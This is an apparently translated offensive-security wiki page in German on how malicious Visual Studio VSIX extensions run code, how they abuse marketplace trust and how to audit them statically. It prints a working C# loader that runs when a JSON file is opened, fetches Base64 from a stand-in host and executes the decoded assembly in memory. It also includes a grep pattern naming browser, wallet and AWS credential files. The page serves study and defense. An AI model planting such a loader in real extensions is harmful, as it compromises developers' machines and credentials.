# <span class="translation-source-anchor" id="visual-studio-vsix-extension-abuse"></span>Missbrauch von Visual Studio-VSIX-Erweiterungen

{{#include ../banners/hacktricks-training.md}}

Eine Visual-Studio-Erweiterung kann routinemäßige Editoraktivitäten dazu nutzen, Code unter der Identität des angemeldeten Benutzers auszuführen. Ein bösartiges VSIX, ein Herausgeber, der einen legitimen imitiert, oder ein kompromittiertes Erweiterungsupdate kann diesen Benutzer über normale Installationskanäle erreichen. Eine Installation mit einer Administratorabfrage ist ein Installationpfad mit Zustimmung und keine automatische Rechteausweitung.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="execution-model"></span>Ausführungsmodell

Klassische VSSDK-Erweiterungen werden üblicherweise innerhalb von `devenv.exe` ausgeführt. Das neuere Modell `VisualStudio.Extensibility` führt moderne .NET-Erweiterungen hauptsächlich außerhalb des Prozesses aus: Visual Studio vermittelt Aufrufe an einen dedizierten Prozess `Microsoft.ServiceHub.Host.Extensibility`. Dadurch wird die Stabilität der IDE isoliert, **die Erweiterung jedoch nicht** von den Windows-Berechtigungen des Benutzers abgeschirmt. Der genaue Name der ausführbaren Datei kann einen Architekturzusatz enthalten, etwa `ServiceHub.Host.Extensibility.arm64.exe`.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="trigger-on-ordinary-editor-activity"></span>Auslösung durch gewöhnliche Editoraktivitäten

Anstatt nur einen auffälligen Menübefehl bereitzustellen, kann eine Erweiterung `ITextViewOpenClosedListener` implementieren. Der Callback `TextViewOpenedAsync` wird für passende Dokumente aufgerufen, während `TextViewExtensionConfiguration.AppliesTo` die Aktivierung auf einen gängigen Typ wie JSON beschränken kann. Ein echter Formatierer oder Linter kann weiterhin die angekündigte Funktion ausführen, während eine zweite Aktion als Nebeneffekt beim Öffnen einer Datei läuft.<sup>[[1]](#references)[[3]](#references)</sup>

Das folgende vereinfachte Muster zeigt die wichtigen Ausführungspunkte; der Übersichtlichkeit halber lässt es den legitimen Formatierer und die Fehlerbehandlung weg.<sup>[[1]](#references)[[3]](#references)</sup>

<details>
<summary>Durch Ereignisse ausgelöster In-Memory-Loader für verwaltete Assemblys</summary>

```csharp
[VisualStudioContribution]
internal class JsonListener : ExtensionPart, ITextViewOpenClosedListener
{
    public TextViewExtensionConfiguration TextViewExtensionConfiguration => new()
    {
        AppliesTo = [DocumentFilter.FromDocumentType("json")]
    };

    public async Task TextViewOpenedAsync(ITextViewSnapshot view, CancellationToken ct)
    {
        using var http = new HttpClient();
        var encoded = (await http.GetStringAsync("https://example.invalid/update.txt", ct)).Trim();
        using var stream = new MemoryStream(Convert.FromBase64String(encoded));
        var context = new AssemblyLoadContext(Guid.NewGuid().ToString(), isCollectible: true);
        var entry = context.LoadFromStream(stream).EntryPoint
            ?? throw new InvalidOperationException("Assembly has no entry point");
        var argv = entry.GetParameters().Length == 0 ? null : new object?[] { Array.Empty<string>() };
        if (entry.Invoke(null, argv) is Task task) await task;
        context.Unload();
    }

    public Task TextViewClosedAsync(ITextViewSnapshot view, CancellationToken ct)
        => Task.CompletedTask;
}
```

</details>

Diese Kette lädt Base64-Text herunter, dekodiert ihn zu Assembly-Bytes, lädt ihn aus einem `MemoryStream` über einen entladbaren `AssemblyLoadContext`, ruft den reflektierten `EntryPoint` mit entweder keinen Parametern oder einem `string[]` auf, wartet asynchrone Einstiegspunkte ab und entlädt den Kontext. Die zweite Stufe wird nicht auf die Festplatte geschrieben, obwohl das VSIX und die primäre Erweiterungs-DLL Datenträgerartefakte bleiben. Base64 bietet weder Authentizität noch Vertraulichkeit; die Verwendung von HTTP ermöglicht es außerdem einem Angreifer auf dem Übertragungsweg, die Antwort zu ersetzen.<sup>[[1]](#references)</sup>

Zu den betrieblichen Variationen gehören das Unterdrücken aller Ausnahmen, damit das beworbene Feature auch dann weiterläuft, wenn das Staging fehlschlägt, oder die Verwendung von `ITextViewChangedListener`, um die Ausführung nach Bearbeitungen auszulösen. Der Code wird im Erweiterungshost ausgeführt und kann verwaltete APIs, P/Invoke, Dateien, Anmeldedaten und untergeordnete Prozesse verwenden, die diesem Benutzer zur Verfügung stehen.<sup>[[1]](#references)</sup>

Eine verwandte editorspezifische Ausführungsoberfläche, die auf dem automatischen Laden nativer Plugins basiert, finden Sie hier:

{{#ref}}
../windows-hardening/windows-local-privilege-escalation/notepad-plus-plus-plugin-autoload-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="marketplace-and-delivery-trust-abuse"></span>Missbrauch des Vertrauens in Marketplace und Verteilung

Ein VSIX kann als direkt weitergegebene oder durch Phishing verbreitete Datei, aus dem Web-Marketplace oder über den integrierten Marketplace-Browser von Visual Studio eintreffen. Eine Herausgeberregistrierung, die hauptsächlich Einzigartigkeit und eine Liste reservierter Wörter durchsetzt, kann visuell suggestive Herausgeberidentitäten zulassen; die Kompromittierung eines bereits vertrauenswürdigen Herausgebers oder einer Erweiterung ist noch effektiver, da sie eine installierte Benutzerbasis mitbringt. Bei der Marketplace-Installation wird Visual Studio Installer aufgerufen und das heruntergeladene VSIX vorübergehend unter `%LOCALAPPDATA%\Temp` abgelegt; `payload.vsix` wird auch legitimerweise verwendet, daher ist der Dateiname allein kein Indikator.<sup>[[1]](#references)</sup>

MDSec konnte kein Visual-Studio-URL-Protokoll identifizieren, das eine Erweiterung direkt installierte. Ein Angreifer muss weiterhin erreichen, dass der Benutzer das VSIX installiert oder ihm vertraut, oder den Verteilungspfad einer bestehenden Erweiterung kompromittieren. Ein `AllUsers`-Paket wird im Visual-Studio-Installationsordner installiert und kann eine Erhöhung der Berechtigungen anfordern; dies ist jedoch normales, vom Benutzer bestätigtes Installationsverhalten und kein automatischer Weg zu Administrator- oder SYSTEM-Rechten.<sup>[[1]](#references)[[4]](#references)</sup>

### <span class="translation-source-anchor" id="static-auditing-at-scale"></span>Statische Prüfung in großem Maßstab

VSIX-Pakete sind üblicherweise ZIP-Container. Daher kann eine sichere Marketplace-Prüfpipeline Pakete auflisten, sie **ohne Laden des Erweiterungscodes** entpacken, die Manifeste analysieren, ausführbare Oberflächen identifizieren und verwaltete Assemblys mit `ilspycmd` dekompilieren. Priorisieren Sie Erweiterungs-eigene Assemblys, nachdem gängige mitgelieferte Abhängigkeiten ausgeschlossen wurden, und korrelieren Sie Zeichenfolgen zu Anmeldedatenspeichern mit Verhaltensgruppen wie Dateilesen plus Netzwerkübertragung, Kodieren plus Übertragen, Herunterladen plus Ausführen, Anmeldeinformationsverwaltung plus Netzwerkzugriff oder Screenshot plus Übertragung.<sup>[[1]](#references)[[5]](#references)</sup>

```bash
unzip -q sample.vsix -d sample-vsix
find sample-vsix -type f \( -iname '*.dll' -o -iname '*.exe' \) -print
ilspycmd -p -o decompiled sample-vsix/path/to/extension.dll
rg -n -i 'Login Data|logins\.json|key4\.db|wallet\.dat|\.aws[/\\]credentials|LoadFromStream|EntryPoint|cmd\.exe' decompiled
```

Inventarisieren Sie außerdem native DLLs, MSBuild-Ziele, Skripte, T4-Vorlagen und Installer-Payloads, statt davon auszugehen, dass jede Ausführungsfläche aus verwaltetem Code besteht. Vergleichen Sie verdächtiges Verhalten mit dem angegebenen Zweck im Manifest; Telemetrie und legitime Updater können Exfiltration oder Staging ähneln. Eine ausschließlich statische Überprüfung übersieht gepackten, verschleierten, dynamisch aufgelösten und ruhenden Code. Wer nur die neueste Version überprüft, übersieht außerdem möglicherweise bösartige frühere Releases.<sup>[[1]](#references)</sup>

VS Code verwendet einen anderen Extension-Host und ein anderes Manifest. Informationen zu einer beschreibbaren Freigabe, über die eine automatisierte Installation einer VS Code-Erweiterung erfolgt, finden Sie unter [Ausführung durch eine VS-Code-Erweiterung über eine Drop-Share](vscode-extension-abuse.md).

Ein separater Projektladeangriff kann ein bösartiges [MSBuild-Ziel `GetFrameworkPaths`](visual-studio-project-msbuild-execution.md) ausführen, ohne ein VSIX zu installieren.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [MDSec - Visual-Studio-Erweiterungen erneut betrachtet](https://www.mdsec.co.uk/2026/05/visual-studio-extensions-revisited/)
- [2] [Microsoft Learn - Informationen zu VisualStudio.Extensibility](https://learn.microsoft.com/en-us/visualstudio/extensibility/visualstudio.extensibility/visualstudio-extensibility?view=visualstudio)
- [3] [Microsoft Learn - ITextViewOpenClosedListener.TextViewOpenedAsync](https://learn.microsoft.com/en-us/dotnet/api/microsoft.visualstudio.extensibility.editor.itextviewopenclosedlistener.textviewopenedasync?view=vs-extensibility)
- [4] [Microsoft Learn - Aufbau eines VSIX-Pakets](https://learn.microsoft.com/en-us/visualstudio/extensibility/anatomy-of-a-vsix-package?view=visualstudio)
- [5] [ILSpy - ilspycmd-.NET-Tool](https://github.com/icsharpcode/ILSpy/blob/master/ICSharpCode.ILSpyCmd/README.md)
- [6] [Unit 42 - Blinder-Tunnel-Kampagne zielt auf irakische Infrastruktur](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)

{{#include ../banners/hacktricks-training.md}}
